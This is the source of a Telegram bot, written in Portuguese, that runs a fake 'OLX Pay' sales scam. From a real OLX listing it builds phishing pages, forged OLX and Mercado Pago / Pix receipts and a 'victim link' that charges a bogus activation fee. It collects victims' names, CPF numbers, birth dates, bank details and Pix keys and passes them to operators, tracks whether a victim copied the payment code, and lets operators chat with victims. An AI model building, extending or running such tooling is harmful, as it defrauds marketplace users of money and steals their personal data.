"""Bot OLX Pay - fluxo de vendas, páginas, comprovantes e eventos."""
import asyncio
import glob
import json
import os
import random
import string
from datetime import datetime
from zoneinfo import ZoneInfo

import requests

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ConversationHandler,
    ContextTypes,
    filters,
    ChatMemberHandler,
)

from scraper import Anuncio, scrape

BASE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(BASE, "out")
os.makedirs(OUT, exist_ok=True)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
SITE_URL = os.environ.get(
    "SITE_URL", "https://olxpay-bot.onrender.com"
).rstrip("/")
CHAT_OPERADOR = int(os.environ.get("CHAT_OPERADOR", "0") or 0)

_admin_ids_env = os.environ.get("ADMIN_IDS") or "8897229820,8414909629"
ADMIN_IDS = {
    int(x.strip())
    for x in _admin_ids_env.split(",")
    if x.strip().lstrip("-").isdigit()
}

(
    ST_LINK,
    ST_COMPRADORA,
    ST_PIX,
    ST_TAXA,
    ST_DESCONTO,
    ST_FORMA,
    ST_QR,
    ST_QR_VALOR,
    ST_QR_CODIGO,
    ST_RESPONDER,
) = range(10)


def _codigo_venda() -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=15))


def _moeda(valor: float) -> str:
    return f"R$ {valor:,.2f}".replace(",", "X").replace(".", ",").replace("X", ".")


def _render_template(nome: str, **ctx) -> str:
    try:
        from pages import CSS
    except Exception:
        CSS = ""

    from jinja2 import Environment, FileSystemLoader, ChoiceLoader

    env = Environment(
        loader=ChoiceLoader(
            [
                FileSystemLoader(BASE),
                FileSystemLoader(os.path.join(BASE, "templates")),
            ]
        )
    )
    return env.get_template(nome).render(css=CSS, **ctx)


def _grupos_ativos() -> set:
    caminho = os.path.join(OUT, "grupos_ativos.json")
    if os.path.exists(caminho):
        try:
            with open(caminho, encoding="utf-8") as f:
                return set(json.load(f))
        except Exception:
            return set()
    return set()


def _salvar_grupos_ativos(grupos: set):
    with open(os.path.join(OUT, "grupos_ativos.json"), "w", encoding="utf-8") as f:
        json.dump(sorted(grupos), f)


def _status_membro(membro) -> str:
    if not membro:
        return ""
    status = getattr(membro, "status", "")
    status = getattr(status, "value", status)
    return str(status).lower().split(".")[-1]


async def _autorizar_grupo(update: Update) -> bool:
    """
    Antes da ativacao, bloqueia o grupo.
    Depois da ativacao, libera TODOS os membros do grupo.
    SOMENTE o comando /ativar verifica se o usuario e adm.
    """
    chat = update.effective_chat
    if not chat or chat.type not in ("group", "supergroup"):
        return True

    if chat.id not in _grupos_ativos():
        await update.effective_message.reply_text(
            "🔒 Bot ainda não ativado neste grupo. "
            "Contate um adm cadastrado para usar /ativar."
        )
        return False

    return True


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await _autorizar_grupo(update):
        return ConversationHandler.END

    await update.message.reply_text(
        "👋 <b>OLX Pay — Bot do Operador</b>\n\n"
        "Manda <b>/novo</b> para começar uma venda.\n"
        "Fluxo: link do anúncio → compradora → Pix → taxa → desconto → forma de pagamento.",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def novo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await _autorizar_grupo(update):
        return ConversationHandler.END

    context.user_data.clear()
    await update.message.reply_text(
        "🔗 <b>Etapa 1/6 — Link do anúncio</b>\n\n"
        "Cole o link do anúncio da OLX aqui:",
        parse_mode="HTML",
    )
    return ST_LINK


async def recebeu_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    url = update.message.text.strip()
    if "olx" not in url.lower():
        await update.message.reply_text("Envie o link do anuncio da OLX:")
        return ST_LINK

    msg = await update.message.reply_text("⏳ Lendo o anuncio...")
    try:
        anuncio = scrape(url)
        if not anuncio.titulo:
            raise RuntimeError("titulo vazio")

        context.user_data["anuncio"] = anuncio
        await msg.edit_text(
            f"✅ <b>Anuncio identificado!</b>\n\n"
            f"📦 {anuncio.titulo}\n"
            f"💰 {_moeda(anuncio.preco)}\n"
            f"📸 Fotos: {len(anuncio.fotos)}\n\n"
            f"👤 <b>Etapa 2/6 — Nome da compradora</b>\n\n"
            f"Digite o nome da pessoa que esta comprando:",
            parse_mode="HTML",
        )
        return ST_COMPRADORA
    except Exception as e:
        print(f"[bot] scrape falhou: {e}")
        await msg.edit_text(
            "Não foi possível extrair o anuncio.\n\n"
            "Manda <b>/novo</b> para tentar novamente.",
            parse_mode="HTML",
        )
        return ConversationHandler.END


async def recebeu_compradora(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["compradora"] = update.message.text.strip()
    await update.message.reply_text(
        "💠 <b>Etapa 3/6 — Pix / QR Code</b>\n\n"
        "Envie a <b>foto do QR Code</b> ou cole o <b>código Pix copia e cola</b> "
        "que a vítima vai pagar:",
        parse_mode="HTML",
    )
    return ST_PIX


async def recebeu_pix(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.photo:
        photo = update.message.photo[-1]
        file = await photo.get_file()
        path = os.path.join(OUT, f"qr_temp_{update.effective_user.id}.png")
        await file.download_to_drive(path)
        context.user_data["pix_path"] = path
        context.user_data.pop("pix_code", None)
    elif update.message.document:
        file = await update.message.document.get_file()
        path = os.path.join(OUT, f"qr_temp_{update.effective_user.id}.png")
        await file.download_to_drive(path)
        context.user_data["pix_path"] = path
        context.user_data.pop("pix_code", None)
    elif update.message.text:
        context.user_data["pix_code"] = update.message.text.strip()
        context.user_data.pop("pix_path", None)
    else:
        await update.message.reply_text(
            "Envie a foto do QR Code ou o código Pix copia e cola:"
        )
        return ST_PIX

    await update.message.reply_text(
        "💰 <b>Etapa 4/6 — Taxa de ativação</b>\n\n"
        "Quanto vai cobrar de taxa? Digite só o valor "
        "(ex: <code>150</code> ou <code>49.90</code>):",
        parse_mode="HTML",
    )
    return ST_TAXA


async def recebeu_taxa(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        taxa = float(
            update.message.text.strip().replace("R$", "").replace(",", ".")
        )
    except Exception:
        await update.message.reply_text(
            "⚠️ Digite só o valor numérico, ex: <code>150</code>",
            parse_mode="HTML",
        )
        return ST_TAXA

    context.user_data["taxa"] = taxa
    await update.message.reply_text(
        "🏷️ <b>Etapa 5/6 — Desconto</b>\n\n"
        "Quantos % de desconto a vítima vai ver? Digite só o número "
        "(ex: <code>0</code> ou <code>10</code>):",
        parse_mode="HTML",
    )
    return ST_DESCONTO


async def recebeu_desconto(update: Update, context: ContextTypes.DEFAULT_TYPE):
    texto = (update.message.text or "").strip().lower()
    if texto in (
        "nenhum",
        "nenhuma",
        "nao",
        "não",
        "sem desconto",
        "zero",
        "0%",
        "vazio",
    ):
        context.user_data["desconto"] = 0.0
    else:
        try:
            import re

            numeros = re.findall(r"\d+(?:[.,]\d+)?", texto)
            context.user_data["desconto"] = (
                float(numeros[0].replace(",", ".")) if numeros else 0.0
            )
        except Exception:
            await update.message.reply_text(
                "⚠️ Digite só o número do desconto, ex: <code>10</code> — "
                "ou digite <b>nenhum</b> para deixar sem desconto.",
                parse_mode="HTML",
            )
            return ST_DESCONTO

    kb = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("💠 PIX", callback_data="forma_pix"),
                InlineKeyboardButton("💳 CARTÃO", callback_data="forma_cartao"),
            ]
        ]
    )
    await update.message.reply_text(
        "💳 <b>Etapa 6/6 — Forma de pagamento</b>\n\n"
        "Escolha a forma de pagamento:",
        parse_mode="HTML",
        reply_markup=kb,
    )
    return ST_FORMA


async def recebeu_forma(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if not await _autorizar_grupo(update):
        return ConversationHandler.END

    context.user_data["forma"] = (
        "PIX" if query.data == "forma_pix" else "CARTÃO"
    )
    await query.edit_message_text(
        f"⏳ Gerando as páginas ({context.user_data['forma']})..."
    )
    try:
        await gerar_tudo(update, context)
    except Exception as e:
        print(f"[bot] gerar_tudo falhou: {e}")
        try:
            await query.message.reply_text(
                f"⚠️ Deu erro gerando as páginas ({e}).\n"
                "Manda /novo e tenta de novo.",
                parse_mode="HTML",
            )
        except Exception:
            pass
    return ConversationHandler.END


def _garantir_qr(codigo: str, pasta: str, ud: dict):
    destino = os.path.join(pasta, "qr.png")
    if ud.get("pix_path") and os.path.exists(ud["pix_path"]):
        import shutil

        shutil.copyfile(ud["pix_path"], destino)
    elif ud.get("pix_code"):
        import qrcode

        qrcode.make(ud["pix_code"]).save(destino)
    else:
        import qrcode

        qrcode.make(f"OLXPAY-{codigo}").save(destino)
    return destino


def _baixar_fotos(anuncio, pasta: str) -> list:
    locais = []
    for i, url in enumerate((anuncio.fotos or [])[:4]):
        try:
            r = requests.get(
                url,
                timeout=10,
                headers={"User-Agent": "Mozilla/5.0"},
            )
            r.raise_for_status()
            nome = f"foto_{i}.jpg"
            with open(os.path.join(pasta, nome), "wb") as f:
                f.write(r.content)
            locais.append(nome)
        except Exception as e:
            print(f"[bot] foto {i} nao baixou ({e}), usando url remota")
            locais.append(url)
    return locais


async def _enviar_recibo_pix(mensagem, pasta: str):
    """Envia o recibo junto com o link, usando PDF se o PNG falhar."""
    try:
        with open(os.path.join(pasta, "recibo.png"), "rb") as f:
            await mensagem.reply_photo(f, caption="🧾 Comprovante Pix")
        return
    except Exception as e:
        print(f"[bot] envio do recibo PNG falhou: {e}")

    try:
        with open(os.path.join(pasta, "recibo.pdf"), "rb") as f:
            await mensagem.reply_document(
                f, caption="🧾 Comprovante Mercado Pago"
            )
    except Exception as e:
        print(f"[bot] envio do recibo PDF falhou: {e}")


async def gerar_tudo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    ud = context.user_data
    anuncio: Anuncio = ud["anuncio"]
    compradora = ud.get("compradora", "")
    taxa = float(ud.get("taxa", 0))
    codigo = _codigo_venda()
    pasta = os.path.join(OUT, codigo)
    os.makedirs(pasta, exist_ok=True)

    agora = datetime.now(ZoneInfo("America/Sao_Paulo"))
    meses = [
        "janeiro",
        "fevereiro",
        "março",
        "abril",
        "maio",
        "junho",
        "julho",
        "agosto",
        "setembro",
        "outubro",
        "novembro",
        "dezembro",
    ]
    data_venda = (
        f"{agora.day:02d} de {meses[agora.month - 1]} de {agora.year} "
        f"às {agora:%H:%M}"
    )

    _garantir_qr(codigo, pasta, ud)
    pix_code = ud.get("pix_code", f"OLXPAY-{codigo}")
    desconto = float(ud.get("desconto", 0) or 0)

    # Os comprovantes são gerados junto com a venda e o link do site.
    try:
        from comprovantes import gerar_comprovante_olx

        gerar_comprovante_olx(
            anuncio,
            compradora,
            codigo,
            os.path.join(pasta, "comprovante_olx.png"),
        )
    except Exception as e:
        print(f"[bot] comprovante_olx falhou: {e}")

    try:
        from recibo_mercado_pago import gerar_recibo_mercado_pago_pdf

        gerar_recibo_mercado_pago_pdf(
            anuncio.preco,
            compradora,
            os.path.join(pasta, "recibo.pdf"),
            desconto=desconto,
        )
    except Exception as e:
        print(f"[bot] recibo PDF falhou: {e}")

    try:
        from recibo_pix_imagem import gerar_recibo_pix_png

        gerar_recibo_pix_png(
            anuncio.preco,
            compradora,
            os.path.join(pasta, "recibo.png"),
            desconto=desconto,
        )
    except Exception as e:
        print(f"[bot] recibo PNG falhou: {e}")

    chat_origem = None
    try:
        chat_origem = update.effective_chat.id
    except Exception:
        pass

    with open(
        os.path.join(pasta, "venda_info.json"), "w", encoding="utf-8"
    ) as f:
        json.dump(
            {
                "chat_id": chat_origem,
                "compradora": compradora,
                "titulo": anuncio.titulo,
                "preco": anuncio.preco,
                "taxa": taxa,
                "pix_code": pix_code,
                "fotos": anuncio.fotos,
            },
            f,
            ensure_ascii=False,
            indent=2,
        )

    anuncio.fotos = _baixar_fotos(anuncio, pasta)

    ctx = dict(
        anuncio=anuncio,
        compradora=compradora,
        codigo_venda=codigo,
        data_venda=data_venda,
        taxa=taxa,
        pix_code=pix_code,
    )
    for nome in ("venda", "dados", "taxa", "pagamento"):
        with open(
            os.path.join(pasta, f"{nome}.html"), "w", encoding="utf-8"
        ) as f:
            f.write(_render_template(f"{nome}.html", **ctx))

    link = f"{SITE_URL}/site/{codigo}"
    texto = (
        f"✅ <b>Venda gerada!</b>\n\n"
        f"📦 {anuncio.titulo}\n"
        f"💰 {_moeda(anuncio.preco)}\n"
        f"👤 Compradora: {compradora}\n"
        f"💰 Taxa: {_moeda(taxa)}\n"
        f"💳 Forma: {ud.get('forma', '')}\n\n"
        f"🔗 <b>Link da vítima:</b>\n{link}"
    )

    if update.callback_query:
        mensagem = update.callback_query.message
        await mensagem.reply_text(texto, parse_mode="HTML")

        try:
            with open(
                os.path.join(pasta, "comprovante_olx.png"), "rb"
            ) as f:
                await mensagem.reply_photo(
                    f, caption="🧾 Comprovante OLX"
                )
        except Exception as e:
            print(f"[bot] envio do comprovante OLX falhou: {e}")

        await _enviar_recibo_pix(mensagem, pasta)
    elif update.message:
        await update.message.reply_text(texto, parse_mode="HTML")
        await _enviar_recibo_pix(update.message, pasta)


async def cancelar(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "❌ Cancelado. Manda /novo para começar de novo."
    )
    return ConversationHandler.END


async def checar_preenchimentos(app):
    vistos = set()
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "dados_*.json")):
            if caminho in vistos:
                continue
            vistos.add(caminho)
            try:
                with open(caminho, encoding="utf-8") as f:
                    d = json.load(f)
            except Exception:
                continue
            try:
                await app.bot.send_message(
                    chat_id=CHAT_OPERADOR,
                    text=(
                        f"🔔 <b>DADOS PREENCHIDOS (formato antigo)</b>\n"
                        f"👤 {d.get('nome', '')}\n"
                        f"📧 {d.get('email', '')}\n"
                        f"📱 {d.get('telefone', '')}"
                    ),
                    parse_mode="HTML",
                )
            except Exception as e:
                print(f"[fichas] erro: {e}")


async def checar_eventos(app):
    vistos = {}
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "eventos_*.json")):
            codigo = os.path.basename(caminho)[8:-5]
            try:
                with open(caminho, encoding="utf-8") as f:
                    eventos = json.load(f)
            except Exception:
                continue

            inicio = vistos.get(codigo, 0)
            for ev in eventos[inicio:]:
                tipo = ev.get("tipo")
                quando = ev.get("quando", "")

                if tipo == "dados_preenchidos":
                    d = ev.get("dados", {})
                    texto = (
                        f"🔔 <b>NOVA VÍTIMA — DADOS PREENCHIDOS</b>\n"
                        f"🛒 Produto: {d.get('produto', '')}\n"
                        f"💰 Taxa: R$ {d.get('taxa', '')}\n"
                        f"📦 Código: <b>{codigo}</b>\n\n"
                        f"👤 Nome: {d.get('nome', '')}\n"
                        f"🪪 CPF: {d.get('cpf', '')}\n"
                        f"🎂 Nascimento: {d.get('nascimento', '')}\n"
                        f"📧 E-mail: {d.get('email', '')}\n"
                        f"📱 Telefone: {d.get('telefone', '')}\n"
                        f"🏦 Banco: {d.get('banco', '')}\n"
                        f"🔑 Chave Pix: {d.get('chavepix', '')}\n"
                        f"🕒 {quando}"
                    )
                elif tipo == "pagamento_acessado":
                    texto = (
                        f"💳 <b>ENTROU NA PÁGINA DE PAGAMENTO</b>\n"
                        f"📦 Código: <b>{codigo}</b>\n"
                        f"🕒 {quando}"
                    )
                elif tipo == "pix_copiado":
                    texto = (
                        f"📋 <b>COPIOU O PIX</b>\n"
                        f"📦 Código: <b>{codigo}</b>\n"
                        f"🕒 {quando}"
                    )
                else:
                    continue

                destino = CHAT_OPERADOR
                try:
                    info_path = os.path.join(
                        OUT, codigo, "venda_info.json"
                    )
                    if os.path.exists(info_path):
                        with open(info_path, encoding="utf-8") as f:
                            destino = (
                                json.load(f).get("chat_id") or CHAT_OPERADOR
                            )
                except Exception:
                    pass

                try:
                    await app.bot.send_message(
                        chat_id=destino,
                        text=texto,
                        parse_mode="HTML",
                    )
                except Exception as e:
                    print(f"[eventos] erro ao avisar: {e}")
            vistos[codigo] = len(eventos)


async def _info_venda(codigo: str) -> dict:
    with open(
        os.path.join(OUT, codigo, "venda_info.json"), encoding="utf-8"
    ) as f:
        return json.load(f)


def _anuncio_info(info: dict) -> Anuncio:
    a = Anuncio()
    a.titulo = info.get("titulo", "")
    a.preco = float(info.get("preco", 0) or 0)
    a.fotos = info.get("fotos", []) or []
    return a


def _salvar_info(codigo: str, info: dict):
    with open(
        os.path.join(OUT, codigo, "venda_info.json"), "w", encoding="utf-8"
    ) as f:
        json.dump(info, f, ensure_ascii=False, indent=2)


def _rerender_pagamento(codigo: str, info: dict):
    ctx = dict(
        anuncio=_anuncio_info(info),
        compradora=info.get("compradora", ""),
        codigo_venda=codigo,
        data_venda="",
        taxa=float(info.get("taxa", 0) or 0),
        pix_code=info.get("pix_code", f"OLXPAY-{codigo}"),
    )
    with open(
        os.path.join(OUT, codigo, "pagamento.html"), "w", encoding="utf-8"
    ) as f:
        f.write(_render_template("pagamento.html", **ctx))


def _rerender_taxa(codigo: str, info: dict):
    ctx = dict(
        anuncio=_anuncio_info(info),
        compradora=info.get("compradora", ""),
        codigo_venda=codigo,
        data_venda="",
        taxa=float(info.get("taxa", 0) or 0),
        pix_code=info.get("pix_code", f"OLXPAY-{codigo}"),
    )
    with open(
        os.path.join(OUT, codigo, "taxa.html"), "w", encoding="utf-8"
    ) as f:
        f.write(_render_template("taxa.html", **ctx))


async def qr_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await _autorizar_grupo(update):
        return ConversationHandler.END

    if not context.args:
        await update.message.reply_text(
            "Use assim:\n\n<code>/qr CODIGO</code>\n\n"
            "Exemplo: <code>/qr ABC123XYZ</code>",
            parse_mode="HTML",
        )
        return ConversationHandler.END

    codigo = context.args[0].strip().upper()
    if not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text(
            f"⚠️ Venda <b>{codigo}</b> não encontrada. "
            "Gere a venda com /novo primeiro.",
            parse_mode="HTML",
        )
        return ConversationHandler.END

    context.user_data["atualizar_codigo"] = codigo
    kb = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton(
                    "💰 Mudar valor do QR", callback_data="qr_valor"
                ),
                InlineKeyboardButton(
                    "📷 Atualizar o código atual",
                    callback_data="qr_codigo",
                ),
            ]
        ]
    )
    await update.message.reply_text(
        f"🔄 <b>Atualizar QR — venda {codigo}</b>\n\n"
        "O que você quer fazer?",
        parse_mode="HTML",
        reply_markup=kb,
    )
    return ST_QR


async def qr_opcao(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    if query.data == "qr_valor":
        await query.edit_message_text(
            "💰 <b>Mudar valor do QR</b>\n\n"
            "Digite o <b>novo valor</b> do QR "
            "(ex: <code>180</code> ou <code>49.90</code>):",
            parse_mode="HTML",
        )
        return ST_QR_VALOR

    await query.edit_message_text(
        "📷 <b>Atualizar o código atual</b>\n\n"
        "Envie a <b>nova foto do QR</b>, o <b>arquivo</b> "
        "ou o <b>código Pix</b>:",
        parse_mode="HTML",
    )
    return ST_QR_CODIGO


async def qr_valor_recebe(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    codigo = context.user_data.get("atualizar_codigo")
    try:
        novo_valor = float(
            update.message.text.strip().replace("R$", "").replace(",", ".")
        )
    except Exception:
        await update.message.reply_text(
            "⚠️ Digite só o valor numérico, ex: <code>180</code>",
            parse_mode="HTML",
        )
        return ST_QR_VALOR

    try:
        info = await _info_venda(codigo)
    except Exception:
        await update.message.reply_text(
            "⚠️ Venda não encontrada. Use: <code>/qr CODIGO</code>",
            parse_mode="HTML",
        )
        return ConversationHandler.END

    info["taxa"] = novo_valor
    _salvar_info(codigo, info)
    _rerender_taxa(codigo, info)
    _rerender_pagamento(codigo, info)
    await update.message.reply_text(
        f"✅ Valor do QR atualizado para <b>{_moeda(novo_valor)}</b> "
        f"na venda <b>{codigo}</b>!",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def qr_codigo_recebe(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    codigo = context.user_data.get("atualizar_codigo")
    if not codigo or not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text(
            "⚠️ Use: <code>/qr CODIGO</code>", parse_mode="HTML"
        )
        return ConversationHandler.END

    pasta = os.path.join(OUT, codigo)
    destino = os.path.join(pasta, "qr.png")

    if update.message.photo:
        await (
            await update.message.photo[-1].get_file()
        ).download_to_drive(destino)
    elif update.message.document:
        await (
            await update.message.document.get_file()
        ).download_to_drive(destino)
    elif update.message.text:
        pix_code = update.message.text.strip()
        import qrcode

        qrcode.make(pix_code).save(destino)
        try:
            info = await _info_venda(codigo)
            info["pix_code"] = pix_code
            _salvar_info(codigo, info)
        except Exception:
            pass
    else:
        await update.message.reply_text(
            "Envie a foto, o arquivo ou o código Pix:"
        )
        return ST_QR_CODIGO

    try:
        _rerender_pagamento(codigo, await _info_venda(codigo))
    except Exception as e:
        print(f"[qr] re-render falhou: {e}")

    await update.message.reply_text(
        f"✅ QR atualizado na venda <b>{codigo}</b>!",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def responder_start(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    if not await _autorizar_grupo(update):
        return ConversationHandler.END

    if not context.args:
        await update.message.reply_text(
            "Use assim:\n\n<code>/responder CODIGO</code>\n\n"
            "Depois digite a mensagem para a vítima.",
            parse_mode="HTML",
        )
        return ConversationHandler.END

    codigo = context.args[0].strip().upper()
    if not os.path.isdir(os.path.join(OUT, codigo)):
        await update.message.reply_text(
            f"⚠️ Venda <b>{codigo}</b> não encontrada.",
            parse_mode="HTML",
        )
        return ConversationHandler.END

    context.user_data["responder_codigo"] = codigo
    await update.message.reply_text(
        f"✍️ Digite a mensagem para a vítima da venda <b>{codigo}</b>:",
        parse_mode="HTML",
    )
    return ST_RESPONDER


async def responder_recebe(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    codigo = context.user_data.get("responder_codigo")
    pasta = os.path.join(OUT, codigo)
    caminho = os.path.join(pasta, "mensagens.json")
    msgs = []

    if os.path.exists(caminho):
        try:
            with open(caminho, encoding="utf-8") as f:
                msgs = json.load(f)
        except Exception:
            msgs = []

    msgs.append(
        {
            "remetente": "operador",
            "texto": update.message.text.strip(),
            "quando": datetime.now().strftime("%H:%M"),
        }
    )
    with open(caminho, "w", encoding="utf-8") as f:
        json.dump(msgs, f, ensure_ascii=False, indent=2)

    await update.message.reply_text(
        f"✅ Mensagem enviada para a vítima da venda <b>{codigo}</b>!",
        parse_mode="HTML",
    )
    return ConversationHandler.END


async def ativar(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Somente um adm cadastrado pode ativar o bot no grupo."""
    chat = update.effective_chat
    if not chat or chat.type not in ("group", "supergroup"):
        await update.message.reply_text(
            "Use o comando /ativar dentro de um grupo."
        )
        return

    usuario = update.effective_user
    if not usuario or usuario.id not in ADMIN_IDS:
        await update.message.reply_text(
            "🔒 Acesso negado. Somente um adm cadastrado pode "
            "ativar o bot neste grupo."
        )
        return

    grupos = _grupos_ativos()
    grupos.add(chat.id)
    _salvar_grupos_ativos(grupos)
    await update.message.reply_text(
        "✅ Bot ativado neste grupo!\n\n"
        "Agora todos os membros do grupo podem usar os comandos."
    )


async def bot_adicionado_ao_grupo(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    """Controla a entrada do bot em grupos e avisa quem pode ativá-lo."""
    membro = update.my_chat_member
    if not membro:
        return

    chat = membro.chat
    if not chat or chat.type not in ("group", "supergroup"):
        return

    status_novo = _status_membro(membro.new_chat_member)
    status_antigo = _status_membro(membro.old_chat_member)

    if status_novo in ("left", "kicked"):
        grupos = _grupos_ativos()
        if chat.id in grupos:
            grupos.discard(chat.id)
            _salvar_grupos_ativos(grupos)
        return

    if status_novo not in ("member", "administrator"):
        return
    if status_antigo not in ("left", "kicked"):
        return

    usuario = membro.from_user
    if usuario and usuario.id in ADMIN_IDS:
        grupos = _grupos_ativos()
        grupos.add(chat.id)
        _salvar_grupos_ativos(grupos)
        texto = (
            "✅ Bot ativado neste grupo pelo adm cadastrado!\n\n"
            "Use /novo para começar uma venda."
        )
    else:
        texto = (
            "🔒 Acesso negado. O bot foi adicionado, mas ainda não está "
            "ativado neste grupo.\n\n"
            "Somente um adm cadastrado pode ativá-lo. "
            "Envie o comando /ativar."
        )

    await context.bot.send_message(chat_id=chat.id, text=texto)


async def checar_chat(app):
    vistos = {}
    while True:
        await asyncio.sleep(3)
        for caminho in glob.glob(os.path.join(OUT, "*", "mensagens.json")):
            pasta = os.path.dirname(caminho)
            codigo = os.path.basename(pasta)
            try:
                with open(caminho, encoding="utf-8") as f:
                    msgs = json.load(f)
            except Exception:
                continue

            inicio = vistos.get(codigo, 0)
            for msg in msgs[inicio:]:
                if msg.get("remetente") == "vitima":
                    destino = CHAT_OPERADOR
                    try:
                        destino = (
                            await _info_venda(codigo)
                        ).get("chat_id") or CHAT_OPERADOR
                    except Exception:
                        pass

                    try:
                        await app.bot.send_message(
                            chat_id=destino,
                            text=(
                                f"💬 <b>CHAT — VITIMA ({codigo})</b>\n\n"
                                f"{msg.get('texto', '')}\n\n"
                                "Responda com: "
                                f"<code>/responder {codigo}</code>"
                            ),
                            parse_mode="HTML",
                        )
                    except Exception as e:
                        print(f"[chat] erro: {e}")
            vistos[codigo] = len(msgs)


async def main_async():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN nao configurada")

    app = Application.builder().token(BOT_TOKEN).build()

    conv = ConversationHandler(
        entry_points=[
            CommandHandler("novo", novo),
            CommandHandler("qr", qr_start),
            CommandHandler("responder", responder_start),
        ],
        states={
            ST_LINK: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, recebeu_link
                )
            ],
            ST_COMPRADORA: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, recebeu_compradora
                )
            ],
            ST_PIX: [
                MessageHandler(filters.PHOTO, recebeu_pix),
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, recebeu_pix
                ),
                MessageHandler(filters.Document.ALL, recebeu_pix),
            ],
            ST_TAXA: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, recebeu_taxa
                )
            ],
            ST_DESCONTO: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, recebeu_desconto
                )
            ],
            ST_FORMA: [
                CallbackQueryHandler(
                    recebeu_forma, pattern="^forma_"
                )
            ],
            ST_QR: [
                CallbackQueryHandler(
                    qr_opcao, pattern="^qr_(valor|codigo)$"
                )
            ],
            ST_QR_VALOR: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, qr_valor_recebe
                )
            ],
            ST_QR_CODIGO: [
                MessageHandler(filters.PHOTO, qr_codigo_recebe),
                MessageHandler(filters.Document.ALL, qr_codigo_recebe),
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, qr_codigo_recebe
                ),
            ],
            ST_RESPONDER: [
                MessageHandler(
                    filters.TEXT & ~filters.COMMAND, responder_recebe
                )
            ],
        },
        fallbacks=[CommandHandler("cancelar", cancelar)],
        allow_reentry=True,
    )

    app.add_handler(ChatMemberHandler(bot_adicionado_ao_grupo))
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("ativar", ativar))
    app.add_handler(conv)

    await app.initialize()
    await app.start()
    await app.updater.start_polling()

    asyncio.create_task(checar_preenchimentos(app))
    asyncio.create_task(checar_eventos(app))
    asyncio.create_task(checar_chat(app))

    print("🤖 Bot rodando...")
    await asyncio.Event().wait()


if __name__ == "__main__":
    asyncio.run(main_async())